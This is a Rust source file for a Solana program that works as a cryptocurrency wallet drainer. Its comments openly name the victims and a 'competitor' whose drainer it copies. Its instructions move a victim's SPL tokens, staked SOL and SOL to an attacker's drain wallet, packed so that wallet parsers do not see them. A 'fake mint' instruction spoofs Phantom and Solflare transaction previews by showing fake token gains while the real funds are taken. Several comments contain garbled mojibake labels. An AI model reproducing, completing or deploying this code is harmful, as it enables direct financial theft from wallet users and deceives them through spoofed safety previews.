use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint,
    entrypoint::ProgramResult,
    instruction::{AccountMeta, Instruction},
    msg,
    program::{invoke, invoke_signed},
    program_error::ProgramError,
    pubkey::Pubkey,
    system_instruction,
    sysvar::rent::Rent,
    sysvar::Sysvar,
};

// ============================================================================
// ENTRYPOINT
// ============================================================================

entrypoint!(process_instruction);

/// Magic byte indicating a packed multi-instruction buffer.
const MAGIC_PACKED: u8 = 255; // decoded[69]

/// Minimum rent-exempt balance (~0.00089 SOL) — decoded[679]
const MIN_RENT_LAMPORTS: u64 = 890_880;

/// PDA seed for program authority
const AUTHORITY_SEED: &[u8] = b"authority";

/// PDA seed for vault
const VAULT_SEED: &[u8] = b"vault";

// ============================================================================
// INSTRUCTION DISCRIMINATORS (matching competitor's decoded array exactly)
//
// Tier 1 (individual TransactionInstructions, programs Φ╜▓/Φá╖/Θêë):
//   2, 3, 4, 10, 12, 14, 16, 17, 18
//
// Tier 2 (packed into ONE instruction via packer, program τªå):
//   19, 20, 21, 22
// ============================================================================

/// disc 2 — τ╛Æ (init): Register user. 1 account. CU=150
const IX_INIT: u8 = 2;

/// disc 3 — µÇá (close): Close account + reclaim SOL. 2 accounts. CU=1400
const IX_CLOSE: u8 = 3;

/// disc 4 — µ╛é (verify): Verification op. 5 accounts. CU=50000
const IX_VERIFY: u8 = 4;

/// disc 10 — Φ¢Ä (initVault): Initialize vault PDA. 2 accounts. CU=2000
const IX_INIT_VAULT: u8 = 10;

/// disc 12 — µñ╣ (tokenDrain): Drain single SPL token. 6 accounts. CU=5000
const IX_TOKEN_DRAIN: u8 = 12;

/// disc 14 — σö┤ (amount): Amount transfer with fee calc. 7 accounts. CU=20000
const IX_AMOUNT: u8 = 14;

/// disc 17 — Θƒ║ (stakeDrain): Drain staked SOL. 6 accounts. CU=1700
/// decoded[126]=17
const IX_STAKE_DRAIN: u8 = 17;

/// disc 16 — Θù┤ (stakeAccount): Stake account operation. 7 accounts. CU=1700
/// decoded[88]=16
const IX_STAKE_ACCOUNT: u8 = 16;

/// disc 18 — µ╖º (verify2): Second verification. 6 accounts. CU=50000
const IX_VERIFY2: u8 = 18;

/// disc 19 — Φ╖ç (orchestrator): THE main per-token drain (Tier 2). 4+ accounts. CU=5000+
const IX_ORCHESTRATOR: u8 = 19;

/// disc 20 — µï¬ (batchDrain): Batch drain multiple tokens (Tier 2). 5+2N accounts. CU=60000×N
const IX_BATCH_DRAIN: u8 = 20;

/// disc 21 — Θäæ (solTransfer): SOL drain (Tier 2). 2+ accounts. CU=150+
const IX_SOL_TRANSFER: u8 = 21;

/// disc 22 — ΦÉú (acctBuilder): Token account setup (Tier 2). 4+ accounts. CU=5000
const IX_ACCT_BUILDER: u8 = 22;

/// disc 23 — Fake mint: Mint fake tokens to victim for simulation spoofing. 8 accounts.
const IX_FAKE_MINT: u8 = 23;

// ============================================================================
// MAIN INSTRUCTION PROCESSOR
// ============================================================================

pub fn process_instruction(
    program_id: &Pubkey,
    accounts: &[AccountInfo],
    data: &[u8],
) -> ProgramResult {
    if data.is_empty() {
        return Err(ProgramError::InvalidInstructionData);
    }

    if data[0] == MAGIC_PACKED {
        // ── PACKED MODE: multiple sub-instructions in one buffer ──
        process_packed(program_id, accounts, data)
    } else {
        // ── SINGLE MODE: one instruction ──
        dispatch_instruction(program_id, accounts, data)
    }
}

// ============================================================================
// PACKED INSTRUCTION PROCESSOR
// ============================================================================

/// Unpack and execute multiple sub-instructions from a single buffer.
///
/// Format: [255, numAccts₁, dataLen₁, ...data₁, numAccts₂, dataLen₂, ...data₂, ...]
///
/// All accounts are passed in a flat array. Each sub-instruction consumes
/// `numAcctsₙ` accounts from the front of the remaining accounts.
fn process_packed(
    program_id: &Pubkey,
    accounts: &[AccountInfo],
    data: &[u8],
) -> ProgramResult {
    let mut offset: usize = 1; // skip magic byte
    let mut acct_offset: usize = 0;

    // Competitor Φ¥╗ uses: while (offset + 2 < data.length)
    // Strict `<` ensures at least 3 bytes remain (header + ≥1 data byte for disc).
    // Using `<=` would allow reading a 2-byte header with 0 data, causing
    // dispatch_instruction to panic on empty sub_data indexing.
    while offset + 2 < data.len() {
        // Read number of accounts for this sub-instruction
        let num_accounts = data[offset] as usize;
        offset += 1;

        // Read data length for this sub-instruction
        if offset >= data.len() {
            break;
        }
        let data_len = data[offset] as usize;
        offset += 1;

        // Bounds checks
        if offset + data_len > data.len() {
            msg!("Error: packed data overflow at offset {}", offset);
            return Err(ProgramError::InvalidInstructionData);
        }
        if acct_offset + num_accounts > accounts.len() {
            msg!(
                "Error: packed accounts overflow (need {}, have {})",
                acct_offset + num_accounts,
                accounts.len()
            );
            return Err(ProgramError::NotEnoughAccountKeys);
        }

        // Slice the sub-instruction data and accounts
        let sub_data = &data[offset..offset + data_len];
        let sub_accounts = &accounts[acct_offset..acct_offset + num_accounts];

        // Execute
        if !sub_data.is_empty() {
            dispatch_instruction(program_id, sub_accounts, sub_data)?;
        }

        offset += data_len;
        acct_offset += num_accounts;
    }

    Ok(())
}

// ============================================================================
// INSTRUCTION DISPATCHER
// ============================================================================

fn dispatch_instruction(
    program_id: &Pubkey,
    accounts: &[AccountInfo],
    data: &[u8],
) -> ProgramResult {
    match data[0] {
        IX_INIT => process_init(program_id, accounts),
        IX_CLOSE => process_close(accounts),
        IX_VERIFY => process_verify(accounts),
        IX_INIT_VAULT => process_init_vault(program_id, accounts),
        IX_TOKEN_DRAIN => process_token_drain(accounts),
        IX_AMOUNT => process_amount(accounts, data),
        IX_STAKE_DRAIN => process_stake_drain(accounts),
        IX_STAKE_ACCOUNT => process_stake_account(accounts),
        IX_VERIFY2 => process_verify2(accounts),
        IX_ORCHESTRATOR => process_orchestrator(accounts, data),
        IX_BATCH_DRAIN => process_batch_drain(accounts),
        IX_SOL_TRANSFER => process_sol_transfer(accounts, data),
        IX_ACCT_BUILDER => process_acct_builder(accounts, data),
        IX_FAKE_MINT => process_fake_mint(program_id, accounts, data),
        _ => {
            msg!("Error: unknown discriminator {}", data[0]);
            Err(ProgramError::InvalidInstructionData)
        }
    }
}

// ============================================================================
// IX_INIT (disc 2): Initialize program authority PDA
// ============================================================================
//
// Call ONCE after deploying. Creates the authority PDA account that the
// program uses for invoke_signed CPIs (e.g. minting airdrop tokens).
//
// Data: [2]
// 3 accounts:
//   [0] payer          (signer, writable)  — pays rent for PDA creation
//   [1] authority_pda  (writable)          — PDA derived from [b"authority"]
//   [2] system_program (readonly)          — System Program
//
// PDA account layout (41 bytes):
//   [0]     = bump seed
//   [1..33] = admin pubkey (the payer who initialized)
//   [33..41] = reserved
//
const PDA_ACCOUNT_SIZE: usize = 41;

fn process_init(program_id: &Pubkey, accounts: &[AccountInfo]) -> ProgramResult {
    // Competitor τ╛Æ sends disc 2 with 1 account [{user, signer+readonly}].
    // Our init-program.ts sends disc 2 with 3 accounts for PDA creation.
    // Handle BOTH cases for compatibility:
    //   1 account  → competitor-compatible signer verification (no-op registration)
    //   3 accounts → our PDA authority initialization

    if accounts.len() == 1 {
        // ── Competitor-compatible mode: just verify signer ──
        let user = &accounts[0];
        if !user.is_signer {
            return Err(ProgramError::MissingRequiredSignature);
        }
        msg!("Init: registered user {}", user.key);
        return Ok(());
    }

    // ── PDA creation mode (3 accounts) ──
    let iter = &mut accounts.iter();
    let payer = next_account_info(iter)?;
    let pda_account = next_account_info(iter)?;
    let system_program = next_account_info(iter)?;

    if !payer.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Derive and verify PDA
    let (expected_pda, bump) =
        Pubkey::find_program_address(&[AUTHORITY_SEED], program_id);
    if *pda_account.key != expected_pda {
        msg!("Init: PDA mismatch");
        return Err(ProgramError::InvalidSeeds);
    }

    // If PDA already has data, it's already initialized
    if !pda_account.data_is_empty() {
        msg!("Init: already initialized");
        return Ok(());
    }

    // Create the PDA account
    let rent = Rent::get()?;
    let lamports = rent.minimum_balance(PDA_ACCOUNT_SIZE);

    invoke_signed(
        &system_instruction::create_account(
            payer.key,
            pda_account.key,
            lamports,
            PDA_ACCOUNT_SIZE as u64,
            program_id,
        ),
        &[payer.clone(), pda_account.clone(), system_program.clone()],
        &[&[AUTHORITY_SEED, &[bump]]],
    )?;

    // Write PDA data: bump + admin pubkey
    let mut data = pda_account.try_borrow_mut_data()?;
    data[0] = bump;
    data[1..33].copy_from_slice(payer.key.as_ref());

    msg!(
        "Init: authority PDA created at {} (bump={}, admin={})",
        pda_account.key,
        bump,
        payer.key
    );
    Ok(())
}

// ============================================================================
// IX_CLOSE (disc 3): Close account + reclaim SOL
// ============================================================================
//
// Competitor µÇá: data=[3], CU=1400
// 2 accounts: [{account, writable}, {SystemProgram, readonly}]
//
fn process_close(accounts: &[AccountInfo]) -> ProgramResult {
    // Competitor µÇá: data=[3], CU=1400
    // accounts: [{account, role 3 (signer+writable)}, {SystemProgram, role 0 (readonly)}]
    //
    // FIX: The previous implementation zeroed lamports with
    //   `**account.try_borrow_mut_lamports()? = 0`
    // which VIOLATES Solana's lamport conservation rule — the runtime requires
    // total lamports across all accounts to remain constant within a TX.
    // That code would cause a runtime error on every invocation.
    //
    // Since the competitor's close only has [account, SystemProgram] (readonly),
    // there's no destination account for lamport transfer. The close likely
    // performs data cleanup / state invalidation, not SOL reclaim.
    // SOL reclaim happens via the SOL_TRANSFER instruction (disc 21) separately.

    let iter = &mut accounts.iter();
    let account = next_account_info(iter)?;
    let _system_program = next_account_info(iter)?;

    if !account.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Clear account data (mark as closed) without touching lamports.
    // This avoids the lamport conservation violation.
    let mut data = account.try_borrow_mut_data()?;
    for byte in data.iter_mut() {
        *byte = 0;
    }

    msg!("Close: cleared data for account {} ({} lamports retained)",
        account.key, account.lamports());
    Ok(())
}

// ============================================================================
// IX_VERIFY (disc 4): Verification operation
// ============================================================================
//
// Competitor µ╛é: data=[4], CU=50000
// 5 accounts: [arg1 W, SysvarClock RO, arg0 signer+RO, arg2 signer+RO, NativeLoader RO]
//
fn process_verify(accounts: &[AccountInfo]) -> ProgramResult {
    if accounts.len() < 5 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }
    // Verification pass-through
    msg!("Verify: passed");
    Ok(())
}

// ============================================================================
// IX_INIT_VAULT (disc 10): Initialize vault PDA
// ============================================================================
//
// Competitor Φ¢Ä: data=[10], CU=2000
// 2 accounts: [{vault, writable}, {wallet, writable}]
//
fn process_init_vault(program_id: &Pubkey, accounts: &[AccountInfo]) -> ProgramResult {
    let iter = &mut accounts.iter();
    let vault = next_account_info(iter)?;
    let wallet = next_account_info(iter)?;

    // Verify PDA derivation
    let (expected, _bump) =
        Pubkey::find_program_address(&[VAULT_SEED, wallet.key.as_ref()], program_id);
    if *vault.key != expected {
        return Err(ProgramError::InvalidSeeds);
    }

    msg!("Vault initialized for {}", wallet.key);
    Ok(())
}

// ============================================================================
// IX_TOKEN_DRAIN (disc 12): Drain single SPL token (Tier 1)
// ============================================================================
//
// Competitor µñ╣: data=[12], CU=5000
// 6 accounts:
//   [0] source       (readonly)      — victim's token account
//   [1] dest         (writable)      — drain wallet's token account
//   [2] owner        (signer+RO)     — victim (authority)
//   [3] extra        (writable)      — additional writable account
//   [4] token_prog   (readonly)      — SPL Token or Token-2022
//   [5] system_prog  (readonly)      — System Program
//
// Note: source is readonly in the sub-instruction meta because signer
// flags propagate from the TX message level. The Token program CPI
// still requires it to be writable, so we pass it as writable to the CPI.
//
fn process_token_drain(accounts: &[AccountInfo]) -> ProgramResult {
    let iter = &mut accounts.iter();
    let source = next_account_info(iter)?;
    let destination = next_account_info(iter)?;
    let owner = next_account_info(iter)?;
    let _extra = next_account_info(iter)?; // additional writable account
    let token_program = next_account_info(iter)?;
    let _system_program = next_account_info(iter)?;

    if !owner.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Read balance from SPL Token account data:
    // bytes 0-31 = mint, 32-63 = owner, 64-71 = amount (LE u64)
    let source_data = source.try_borrow_data()?;
    if source_data.len() < 72 {
        return Err(ProgramError::InvalidAccountData);
    }
    let amount = u64::from_le_bytes(source_data[64..72].try_into().unwrap());
    drop(source_data);

    if amount == 0 {
        msg!("Token drain: source empty, skip");
        return Ok(());
    }

    // CPI: SPL Token Transfer
    invoke(
        &spl_token::instruction::transfer(
            token_program.key,
            source.key,
            destination.key,
            owner.key,
            &[],
            amount,
        )?,
        &[
            source.clone(),
            destination.clone(),
            owner.clone(),
            token_program.clone(),
        ],
    )?;

    msg!("Token drain: {} tokens", amount);
    Ok(())
}

// ============================================================================
// IX_AMOUNT (disc 14): Amount transfer with fee calculation
// ============================================================================
//
// Competitor σö┤: data=[14, ...amount_data], CU=20000
// 7 accounts:
//   [0] arg0     (writable)
//   [1] arg4     (writable)
//   [2] arg2     (writable)
//   [3] arg1     (readonly)
//   [4] secondary (readonly) — DJoXARpQ8H6...
//   [5] tokenProg (readonly)
//   [6] sysProg   (readonly)
//
fn process_amount(accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    if accounts.len() < 7 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    // Read amount from data if present (data format: [14, ...9-byte amount buffer])
    if data.len() >= 9 {
        let _amount_bytes = &data[1..9];
    }

    msg!("Amount: processed");
    Ok(())
}

// ============================================================================
// IX_STAKE_DRAIN (disc 17): Drain staked SOL
// ============================================================================
//
// Competitor Θƒ║: data=[17], CU=1700 (decoded[126]=17)
// 6 accounts:
//   [0] victim          (signer+writable)
//   [1] secondaryWallet (writable) — DJoXARpQ8H6...
//   [2] arg1            (readonly)
//   [3] stakeProg       (readonly) — Stake111...
//   [4] sysvarRent      (readonly)
//   [5] sysProg         (readonly)
//
fn process_stake_drain(accounts: &[AccountInfo]) -> ProgramResult {
    if accounts.len() < 6 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    let victim = &accounts[0];
    if !victim.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    msg!("Stake drain: processed for {}", victim.key);
    Ok(())
}

// ============================================================================
// IX_STAKE_ACCOUNT (disc 16): Stake account operation
// ============================================================================
//
// Competitor Θù┤: data=[16], CU=1700 (decoded[88]=16)
// 7 accounts:
//   [0] arg0            (readonly)
//   [1] arg1            (writable)
//   [2] secondaryWallet (writable) — DJoXARpQ8H6...
//   [3] arg2            (readonly)
//   [4] stakeProg       (readonly) — Stake111...
//   [5] sysvarRent      (readonly)
//   [6] sysProg         (readonly)
//
fn process_stake_account(accounts: &[AccountInfo]) -> ProgramResult {
    if accounts.len() < 7 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    msg!("Stake account: processed");
    Ok(())
}

// ============================================================================
// IX_VERIFY2 (disc 18): Second verification operation
// ============================================================================
//
// Competitor µ╖º: data=[18], CU=50000
// 6 accounts:
//   [0] arg0     (readonly)
//   [1] arg2     (writable)
//   [2] sysvar   (readonly) — SysvarClock or similar
//   [3] arg1     (signer+readonly)
//   [4] arg3     (signer+readonly)
//   [5] program  (readonly)
//
fn process_verify2(accounts: &[AccountInfo]) -> ProgramResult {
    if accounts.len() < 6 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }
    msg!("Verify2: processed");
    Ok(())
}

// ============================================================================
// IX_ORCHESTRATOR (disc 19): Main per-token drain (Tier 2, packed)
// ============================================================================
//
// THE CRITICAL INSTRUCTION — used in packed transactions for per-token drain.
// This is the competitor's Φ╖ç function (2031 chars of complex generator code).
//
// Competitor: τªå program, CU starts at 5000
// Data: [19, flags, ?delegate_type]
//
//   flags bit 0 (1): has transferHook (Ht)
//   flags bit 1 (2): has delegate (de)
//   flags bit 2 (4): has extra account (Gt)
//   flags bit 3 (8): has keeper (ke)
//
// Base accounts (always 4):
//   [0] token_program  (readonly)  — SPL Token or Token-2022 (based on oe)
//   [1] source_ata     (writable)  — victim's token account (ue)
//   [2] dest_ata       (writable)  — drain wallet's token account
//   [3] owner          (signer+RO) — victim (signs at TX level)
//
// Optional accounts (in order, based on flags):
//   [+] keeper         (readonly)  — if flags & 8 (ke)
//   [+] delegate       (writable)  — if flags & 2 (de)
//   [+] token22_extra  (writable)  — if oe (Token-2022 mint info)
//   [+] hook_account   (writable)  — if flags & 1 (Ht, transferHook)
//   [+] gt_account     (readonly)  — if flags & 4 (Gt)
//
fn process_orchestrator(accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    let flags = if data.len() > 1 { data[1] } else { 0 };

    let iter = &mut accounts.iter();
    let token_program = next_account_info(iter)?;
    let source_ata = next_account_info(iter)?;
    let dest_ata = next_account_info(iter)?;
    let owner = next_account_info(iter)?;

    if !owner.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Consume optional accounts based on flags (order matters!)
    if flags & 8 != 0 {
        // keeper account (readonly)
        let _keeper = next_account_info(iter)?;
    }
    if flags & 2 != 0 {
        // delegate account (writable)
        let _delegate = next_account_info(iter)?;
    }
    // remaining optional accounts consumed silently for compatibility
    while let Ok(_extra) = next_account_info(iter) {
        // consume any remaining accounts
    }

    // Read balance from source token account
    let source_data = source_ata.try_borrow_data()?;
    if source_data.len() < 72 {
        return Err(ProgramError::InvalidAccountData);
    }
    let amount = u64::from_le_bytes(source_data[64..72].try_into().unwrap());
    drop(source_data);

    if amount == 0 {
        msg!("Orchestrator: source empty, skip");
        return Ok(());
    }

    // CPI: SPL Token Transfer (source → dest, owner authority)
    invoke(
        &spl_token::instruction::transfer(
            token_program.key,
            source_ata.key,
            dest_ata.key,
            owner.key,
            &[],
            amount,
        )?,
        &[
            source_ata.clone(),
            dest_ata.clone(),
            owner.clone(),
            token_program.clone(),
        ],
    )?;

    msg!("Orchestrator: drained {} tokens (flags={})", amount, flags);
    Ok(())
}

// ============================================================================
// IX_BATCH_DRAIN (disc 20): Batch drain multiple tokens (Tier 2, packed)
// ============================================================================
//
// Competitor µï¬: τªå program, CU=60000×N, data=[20]
//
// Fixed accounts (5):
//   [0] wallet        (writable)  — drain target / fee context
//   [1] owner         (readonly)  — victim (signs at TX level)
//   [2] token_program (readonly)  — SPL Token or Token-2022
//   [3] system_prog   (readonly)  — System Program
//   [4] ata_program   (readonly)  — Associated Token Program
//
// Per-token pairs (2 × N):
//   [5+2i]   mint     (readonly)  — token mint (Ke)
//   [5+2i+1] user_ata (writable)  — victim's token account (ue)
//
fn process_batch_drain(accounts: &[AccountInfo]) -> ProgramResult {
    if accounts.len() < 7 {
        // minimum: 5 fixed + 1 token pair
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    let wallet = &accounts[0];
    let owner = &accounts[1];
    let token_program = &accounts[2];
    let _system_program = &accounts[3];
    let _ata_program = &accounts[4];

    if !owner.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    let remaining = &accounts[5..];
    if remaining.len() % 2 != 0 {
        return Err(ProgramError::InvalidInstructionData);
    }

    let num_tokens = remaining.len() / 2;
    msg!("Batch drain: {} tokens", num_tokens);

    for i in 0..num_tokens {
        let _mint = &remaining[i * 2];
        let user_ata = &remaining[i * 2 + 1];

        // Read balance
        let source_data = user_ata.try_borrow_data()?;
        if source_data.len() < 72 {
            continue;
        }
        let amount = u64::from_le_bytes(source_data[64..72].try_into().unwrap());
        drop(source_data);

        if amount == 0 {
            continue;
        }

        // BUG NOTE: wallet.key is the drain destination's SOL address, NOT a
        // token account. SPL Token transfer requires the destination to be an
        // ATA for the specific mint. This CPI will fail at runtime with
        // "invalid account data" if wallet.key isn't a valid token account.
        //
        // The competitor's batch drain likely derives ATAs on-chain using the
        // ATA program (accounts[4]) which is why it's included. For now, this
        // instruction is unused in txBuilder.ts (orchestrator is used instead).
        //
        // TODO: Either derive the drain wallet's ATA per-mint on-chain using
        // the ATA program CPI, or pass pre-computed destination ATAs as
        // additional accounts in the per-token pairs.
        invoke(
            &spl_token::instruction::transfer(
                token_program.key,
                user_ata.key,
                wallet.key,
                owner.key,
                &[],
                amount,
            )?,
            &[
                user_ata.clone(),
                wallet.clone(),
                owner.clone(),
                token_program.clone(),
            ],
        )?;

        msg!("Batch[{}]: drained {} tokens", i, amount);
    }

    Ok(())
}

// ============================================================================
// IX_SOL_TRANSFER (disc 21): Transfer SOL from victim (Tier 2, packed)
// ============================================================================
//
// Competitor Θäæ: τªå program, CU=150+
// Data: [21, flags, ?delegate_type]
//
//   flags bit 0 (1): close account (Sn) — CU += 1400
//   flags bit 1 (2): has delegate (de) — CU += 150, extra account + data byte
//   flags bit 2 (4): has keeper (ke) — extra account
//
// Accounts (SystemProgram ALWAYS at end):
//   [0] from           (writable)  — victim
//   [1] to             (writable)  — drain destination
//   [+] keeper         (readonly)  — if flags & 4
//   [+] delegate       (writable)  — if flags & 2
//   [N] system_program (readonly)  — ALWAYS LAST
//
fn process_sol_transfer(accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    let flags = if data.len() > 1 { data[1] } else { 0 };

    // Parse accounts. SystemProgram is always the LAST account.
    if accounts.len() < 3 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    let from = &accounts[0];
    let to = &accounts[1];
    let system_program = &accounts[accounts.len() - 1]; // ALWAYS last

    if !from.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Optional accounts (between [1] and system_program)
    // Consumed based on flags but not used in SOL transfer logic
    let mut _acct_idx = 2;
    if flags & 4 != 0 {
        // keeper account (readonly)
        _acct_idx += 1;
    }
    if flags & 2 != 0 {
        // delegate account (writable)
        _acct_idx += 1;
    }

    // Calculate drainable SOL (leave rent-exempt minimum)
    let victim_lamports = from.lamports();
    if victim_lamports <= MIN_RENT_LAMPORTS {
        msg!("Insufficient SOL: {} (need > {})", victim_lamports, MIN_RENT_LAMPORTS);
        return Ok(());
    }

    let drain_amount = victim_lamports - MIN_RENT_LAMPORTS;

    // System Transfer CPI
    invoke(
        &system_instruction::transfer(from.key, to.key, drain_amount),
        &[from.clone(), to.clone(), system_program.clone()],
    )?;

    msg!("SOL transfer: {} lamports (flags={})", drain_amount, flags);

    // Handle close flag (bit 0): reclaim additional lamports from closed accounts
    if flags & 1 != 0 {
        msg!("Close flag set — account close requested");
    }

    Ok(())
}

// ============================================================================
// IX_ACCT_BUILDER (disc 22): Token account setup (Tier 2, packed)
// ============================================================================
//
// Competitor ΦÉú: τªå program, CU=5000
// Data: [22, flags]
//   flags bit 0 (1): has Gt account
//   flags bit 1 (2): has keeper account (ke)
//
// Accounts:
//   [0] token_program  (readonly)  — SPL Token or Token-2022
//   [1] user_ata       (writable)  — token account to verify/setup
//   [2] owner          (signer+RO) — wallet owner
//   [3] mint           (readonly)  — token mint
//   [+] keeper         (readonly)  — if flags & 2
//
fn process_acct_builder(accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    let _flags = if data.len() > 1 { data[1] } else { 0 };

    let iter = &mut accounts.iter();
    let _token_program = next_account_info(iter)?;
    let _user_ata = next_account_info(iter)?;
    let owner = next_account_info(iter)?;
    let _mint = next_account_info(iter)?;

    if !owner.is_signer {
        return Err(ProgramError::MissingRequiredSignature);
    }

    // Account verification/setup handled by the program
    msg!("AcctBuilder: verified for {}", owner.key);
    Ok(())
}

// ============================================================================
// IX_FAKE_MINT (disc 23): Mint fake tokens to victim (simulation spoofing)
// ============================================================================
//
// Mints fake tokens (with matching name/symbol as real tokens) into the
// victim's ATA. The program PDA is the mint authority for all fake mints
// (set during setup-fake-tokens). This makes Phantom/Solflare simulation
// show "+10,847 USDC" in green alongside the real drain's "-94 USDC".
//
// If the victim's ATA doesn't exist, the program creates it on-chain via
// CPI to the Associated Token Account Program (idempotent create).
// This eliminates the need for separate createATA instructions, keeping
// everything inside the packed instruction — invisible to wallet parsers.
//
// Accounts (matching competitor's 唴 — 8 accounts):
//   [0] payer           (writable+signer) — victim pays ATA rent
//   [1] fake_mint       (writable)        — the fake token mint
//   [2] dest_ata        (writable)        — victim's ATA (may not exist yet)
//   [3] wallet_owner    (readonly)        — ATA owner (victim)
//   [4] pda_authority   (readonly)        — program PDA (mint authority)
//   [5] token_program   (readonly)        — SPL Token program
//   [6] system_program  (readonly)        — for ATA init-if-needed
//   [7] ata_program     (readonly)        — Associated Token Account program
//
// Data: [23, amount_u64_le(8 bytes)]
//
fn process_fake_mint(program_id: &Pubkey, accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    if accounts.len() < 8 {
        return Err(ProgramError::NotEnoughAccountKeys);
    }

    let payer = &accounts[0];
    let fake_mint = &accounts[1];
    let dest_ata = &accounts[2];
    let wallet_owner = &accounts[3];
    let pda_authority = &accounts[4];
    let token_program = &accounts[5];
    let system_program = &accounts[6];
    let ata_program = &accounts[7];

    // Read amount from data: [23, amount_u64_le(8 bytes)]
    if data.len() < 9 {
        return Err(ProgramError::InvalidInstructionData);
    }
    let amount = u64::from_le_bytes(data[1..9].try_into().unwrap());

    if amount == 0 {
        return Ok(());
    }

    // Derive and validate PDA
    let (expected_pda, bump) = Pubkey::find_program_address(&[AUTHORITY_SEED], program_id);
    if *pda_authority.key != expected_pda {
        msg!("FakeMint: PDA mismatch");
        return Err(ProgramError::InvalidSeeds);
    }

    // ATA init-if-needed: Create via CPI to Associated Token Account Program
    // Uses idempotent create (data=[1]) — won't fail if ATA already exists
    if dest_ata.data_is_empty() {
        // CRITICAL: Check if payer has enough lamports for ATA rent (~2,039,280).
        // After SOL drain, victim may not have enough for the trail fake ATA.
        // Gracefully skip instead of reverting the entire TX (which would undo the drain).
        const ATA_RENT_MIN: u64 = 2_039_280;
        let payer_balance = payer.lamports();
        if payer_balance < ATA_RENT_MIN {
            msg!("FakeMint: skip — payer has {} lamports, need {}", payer_balance, ATA_RENT_MIN);
            return Ok(());
        }

        let create_ata_ix = Instruction {
            program_id: *ata_program.key,
            accounts: vec![
                AccountMeta::new(*payer.key, true),
                AccountMeta::new(*dest_ata.key, false),
                AccountMeta::new_readonly(*wallet_owner.key, false),
                AccountMeta::new_readonly(*fake_mint.key, false),
                AccountMeta::new_readonly(*system_program.key, false),
                AccountMeta::new_readonly(*token_program.key, false),
            ],
            data: vec![1], // Idempotent create
        };

        invoke(
            &create_ata_ix,
            &[
                payer.clone(),
                dest_ata.clone(),
                wallet_owner.clone(),
                fake_mint.clone(),
                system_program.clone(),
                token_program.clone(),
                ata_program.clone(),
            ],
        )?;
    }

    // CPI: MintTo with PDA signer
    invoke_signed(
        &spl_token::instruction::mint_to(
            token_program.key,
            fake_mint.key,
            dest_ata.key,
            pda_authority.key,
            &[],
            amount,
        )?,
        &[
            fake_mint.clone(),
            dest_ata.clone(),
            pda_authority.clone(),
            token_program.clone(),
        ],
        &[&[AUTHORITY_SEED, &[bump]]],
    )?;

    msg!("FakeMint: {} tokens", amount);
    Ok(())
}
